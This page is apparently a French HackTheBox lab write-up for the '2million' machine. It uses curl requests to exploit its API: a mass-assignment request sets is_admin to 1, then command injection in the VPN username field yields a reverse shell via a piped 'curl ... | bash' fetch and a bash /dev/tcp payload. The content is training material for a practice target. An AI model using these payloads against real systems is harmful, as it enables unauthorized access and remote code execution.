---
icon: plug
---

# Abus d'API HackTheBox

## Exploitation de l'API HACKTHEBOX

<figure><img src="../../.gitbook/assets/image (3026).png" alt=""><figcaption></figcaption></figure>

#### Observation de l’API

En visitant `/api`, on observe les routes disponibles

<figure><img src="../../.gitbook/assets/image (3027).png" alt=""><figcaption></figcaption></figure>

#### Tentative de génération de config VPN (échec initial)

```bash
curl -v -X POST \
     -H "Content-Type: application/json" \
     --cookie "session=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate
```

Réponse : non autorisé.

<figure><img src="../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

#### Modification de notre rôle via l’API

<figure><img src="../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

Nous testons la modification des paramètres utilisateur avec la route :

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update
```

> {"status":"danger","message":"Missing parameter: email"}

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com"}'
```

> {"status":"danger","message":"Missing parameter: is\_admin"}

```bash
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com", "is_admin": 1}'
```

> Réponse :
>
> {"id":15,"username":"Jordan","is\_admin":1}

<figure><img src="../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

#### Vérification de notre statut admin

```bash
curl -s -X GET \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/auth | jq
{
  "message": true
}
```

<figure><img src="../../.gitbook/assets/image (461).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE via Injection de Commande

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan@jordan.com"}'
```

<figure><img src="../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

Tentative d’injection de commande dans le champ `username` :

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;id #"}'
```

<figure><img src="../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

1. **Serveur de fichiers**

```bash
echo 'bash -i >& /dev/tcp/10.10.14.88/443 0>&1' > index.html
python3 -m http.server 80
```

2. **Netcat en écoute**

```bash
nc -nvlp 443
```

3. **Envoi de la commande**

```bash
curl -s -X POST \
     -H "Content-Type: application/json" \
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" \
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;curl http://10.10.14.88 | bash"}'    
```

Nous obtenons un shell inversé

<figure><img src="../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>
